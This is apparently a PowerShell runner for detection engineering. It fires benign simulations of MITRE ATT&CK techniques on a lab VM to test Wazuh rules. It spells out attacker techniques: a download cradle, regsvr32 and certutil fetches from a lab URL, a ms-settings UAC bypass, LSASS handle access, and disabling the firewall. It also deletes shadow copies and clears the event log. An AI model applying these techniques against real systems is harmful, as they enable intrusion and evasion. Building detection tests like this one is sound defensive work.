<#
.SYNOPSIS
  Safe, repeatable Windows lab attack scenario runner for wazuh-detection core rules.
  Appends UTC start/end timestamps to C:\Tools\runs.csv for eval\score.py.

.DESCRIPTION
  Only run on the isolated lab VM (win-ep01).
  Destructive / log-clearing scenarios (100501, 100502, 100721) are SKIPPED unless
  -IncludeDestructive is explicitly passed (run them LAST before reverting snapshot).

.EXAMPLE
  .\run-all-windows.ps1 -Config B -Runs 3
  .\run-all-windows.ps1 -Config C -Only 100201,100202 -Runs 1
  .\run-all-windows.ps1 -Config C -DryRun
#>
param(
  [ValidateSet("A","B","C")] [string]$Config = "C",
  [string[]]$Only = @(),
  [int]$Runs = 1,
  [string]$LabUrl = "http://192.168.56.10/lab-test-nonexistent",
  [string]$CsvPath = "C:\Tools\runs.csv",
  [string]$HostName = "win-ep01",
  [switch]$IncludeDestructive,
  [switch]$DryRun
)

$ErrorActionPreference = "Continue"
$csvDir = Split-Path -Parent $CsvPath
if (-not $DryRun -and $csvDir -and -not (Test-Path $csvDir)) {
  New-Item -ItemType Directory -Force -Path $csvDir | Out-Null
}

function Write-RunLog {
  param($RunId, $Scenario, $Technique, $RuleId, $StartUtc, $EndUtc, $Notes = "")
  $row = [pscustomobject]@{
    run_id    = $RunId
    scenario  = $Scenario
    technique = $Technique
    rule_id   = $RuleId
    config    = $Config
    host      = $HostName
    start_utc = $StartUtc
    end_utc   = $EndUtc
    notes     = $Notes
  }
  $row | Export-Csv -Append -NoTypeInformation -Path $CsvPath
}

function Invoke-Scenario {
  param(
    [string]$RuleId,
    [string]$Technique,
    [string]$Scenario,
    [bool]$Destructive = $false,
    [scriptblock]$Action
  )
  if ($Only.Count -gt 0 -and ($Only -notcontains $RuleId)) { return }
  if ($Destructive -and -not $IncludeDestructive) {
    Write-Host "[SKIP] $RuleId ($Technique) $Scenario — pass -IncludeDestructive to run (last!)" -ForegroundColor Yellow
    return
  }
  for ($i = 1; $i -le $Runs; $i++) {
    $runId = "{0}-{1}-r{2}-{3}" -f $Config, $RuleId, $i, [DateTime]::UtcNow.ToString("yyyyMMddTHHmmss")
    if ($DryRun) {
      Write-Host "[DRY] $runId | $Technique | $Scenario"
      continue
    }
    Write-Host "[RUN] $runId | $Technique | $Scenario" -ForegroundColor Cyan
    $start = [DateTime]::UtcNow.ToString("o")
    $note = ""
    try {
      & $Action
    } catch {
      $note = "err: $($_.Exception.Message)"
    }
    $end = [DateTime]::UtcNow.ToString("o")
    Write-RunLog -RunId $runId -Scenario $Scenario -Technique $Technique -RuleId $RuleId -StartUtc $start -EndUtc $end -Notes $note
    Start-Sleep -Seconds 3
  }
}

# --- Execution ---
Invoke-Scenario "100201" "T1059.001" "ps-encoded-enc-short" $false {
  $enc = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes("Write-Output 'lab-100201'"))
  powershell.exe -NoProfile -enc $enc | Out-Null
}

Invoke-Scenario "100202" "T1059.001" "ps-download-cradle" $false {
  powershell.exe -NoProfile -Command "try { Invoke-WebRequest -Uri '$LabUrl' -TimeoutSec 2 -ErrorAction Stop | Out-Null } catch {}"
}

Invoke-Scenario "100203" "T1059.003" "ps-spawns-cmd-c" $false {
  powershell.exe -NoProfile -Command "cmd.exe /c echo lab-100203" | Out-Null
}

Invoke-Scenario "100204" "T1047" "wmi-process-create" $false {
  Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{ CommandLine = "cmd.exe /c echo lab-100204" } | Out-Null
}

# --- Persistence ---
Invoke-Scenario "100301" "T1053.005" "schtasks-create" $false {
  $tn = "WazuhLabTask"
  try {
    schtasks.exe /create /tn $tn /tr "cmd.exe /c echo lab-100301" /sc once /st 23:59 /f | Out-Null
  } finally {
    schtasks.exe /delete /tn $tn /f 2>$null | Out-Null
  }
}

Invoke-Scenario "100302" "T1547.001" "registry-run-key" $false {
  $path = "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run"
  $name = "WazuhLabPersist"
  try {
    Set-ItemProperty -Path $path -Name $name -Value "cmd.exe /c echo lab-100302" -Force
  } finally {
    Remove-ItemProperty -Path $path -Name $name -ErrorAction SilentlyContinue
  }
}

Invoke-Scenario "100303" "T1543.003" "sc-create-service" $false {
  $svc = "WazuhLabSvc"
  try {
    sc.exe create $svc binPath= "cmd.exe /c echo lab-100303" start= demand | Out-Null
  } finally {
    sc.exe delete $svc 2>$null | Out-Null
  }
}

Invoke-Scenario "100304" "T1136.001" "local-account-create" $false {
  $u = "wazuhlabtmp"
  $pw = ConvertTo-SecureString "Lab!Tmp2026#Aa" -AsPlainText -Force
  try {
    New-LocalUser -Name $u -Password $pw -Description "temp lab test" -ErrorAction Stop | Out-Null
  } finally {
    Remove-LocalUser -Name $u -ErrorAction SilentlyContinue
  }
}

# --- Privilege Escalation ---
Invoke-Scenario "100401" "T1548.002" "uac-bypass-ms-settings-key" $false {
  $k = "HKCU:\Software\Classes\ms-settings\Shell\Open\command"
  try {
    New-Item -Path $k -Force | Out-Null
    Set-ItemProperty -Path $k -Name "DelegateExecute" -Value "" -Force
    Set-ItemProperty -Path $k -Name "(default)" -Value "cmd.exe /c echo lab-100401" -Force
  } finally {
    Remove-Item -Path "HKCU:\Software\Classes\ms-settings" -Recurse -Force -ErrorAction SilentlyContinue
  }
}

# --- Defense Evasion ---
Invoke-Scenario "100503" "T1218.011" "rundll32-javascript" $false {
  rundll32.exe 'javascript:"\..\mshtml,RunHTMLApplication ";document.write();window.close()' | Out-Null
}

Invoke-Scenario "100504" "T1218.005" "mshta-vbscript" $false {
  mshta.exe 'vbscript:Execute("close")' | Out-Null
}

Invoke-Scenario "100505" "T1218.010" "regsvr32-squiblydoo" $false {
  regsvr32.exe /s /n /u /i:"$LabUrl.sct" scrobj.dll | Out-Null
}

# --- Credential Access ---
Invoke-Scenario "100111" "T1003.001" "lsass-openprocess-0x1010" $false {
  # Benign handle-open check (no memory read or dump written to disk).
  $code = @'
using System;
using System.Runtime.InteropServices;
public class LabLsass {
  [DllImport("kernel32.dll", SetLastError=true)]
  public static extern IntPtr OpenProcess(uint access, bool inherit, int pid);
  [DllImport("kernel32.dll")]
  public static extern bool CloseHandle(IntPtr h);
}
'@
  Add-Type -TypeDefinition $code -ErrorAction SilentlyContinue
  $pidLsass = (Get-Process -Name lsass).Id
  $h = [LabLsass]::OpenProcess(0x1010, $false, $pidLsass)
  if ($h -ne [IntPtr]::Zero) { [LabLsass]::CloseHandle($h) | Out-Null }
}

# --- Discovery ---
Invoke-Scenario "100601" "T1082" "systeminfo-discovery" $false { systeminfo.exe | Out-Null }
Invoke-Scenario "100602" "T1087" "account-discovery-whoami-netuser" $false {
  whoami.exe | Out-Null
  net.exe user | Out-Null
}
Invoke-Scenario "100603" "T1057" "process-discovery-tasklist" $false { tasklist.exe | Out-Null }
Invoke-Scenario "100604" "T1083" "file-discovery-dir-s" $false { cmd.exe /c "dir /s C:\Tools" | Out-Null }

# --- C2 / Collection ---
Invoke-Scenario "100701" "T1105" "certutil-urlcache" $false {
  certutil.exe -urlcache -split -f "$LabUrl" "$env:TEMP\lab-100701.tmp" 2>$null | Out-Null
  Remove-Item "$env:TEMP\lab-100701.tmp" -Force -ErrorAction SilentlyContinue
}

Invoke-Scenario "100711" "T1560" "compress-archive" $false {
  $src = Join-Path $env:TEMP "wazuh-lab-src"
  $zip = Join-Path $env:TEMP "wazuh-lab-out.zip"
  try {
    New-Item -ItemType Directory -Force $src | Out-Null
    Set-Content -Path (Join-Path $src "sample.txt") -Value "lab-100711"
    powershell.exe -NoProfile -Command "Compress-Archive -Path '$src' -DestinationPath '$zip' -Force" | Out-Null
  } finally {
    Remove-Item $src, $zip -Recurse -Force -ErrorAction SilentlyContinue
  }
}

# --- Destructive / Disruptive (ONLY with -IncludeDestructive; run LAST!) ---
Invoke-Scenario "100502" "T1562.001" "firewall-disable-restore" $true {
  try {
    netsh.exe advfirewall set allprofiles state off | Out-Null
  } finally {
    netsh.exe advfirewall set allprofiles state on | Out-Null
  }
}

Invoke-Scenario "100721" "T1490" "vssadmin-delete-shadows" $true {
  # Dry-ish check: runs vssadmin delete shadows on a non-existent shadow ID so no real snapshots vanish.
  vssadmin.exe delete shadows /shadow="{00000000-0000-0000-0000-000000000000}" /quiet 2>$null | Out-Null
}

Invoke-Scenario "100501" "T1070.001" "clear-security-eventlog" $true {
  wevtutil.exe cl Security | Out-Null
}

Write-Host "Done. Run log written to $CsvPath" -ForegroundColor Green
Write-Host "Note: cross-host scenarios 100102 (RDP/SMB brute force), 100611 (RDP 4624 type 10), and 100612 (SMB 4624 type 3) are documented in attacks/README.md." -ForegroundColor Gray
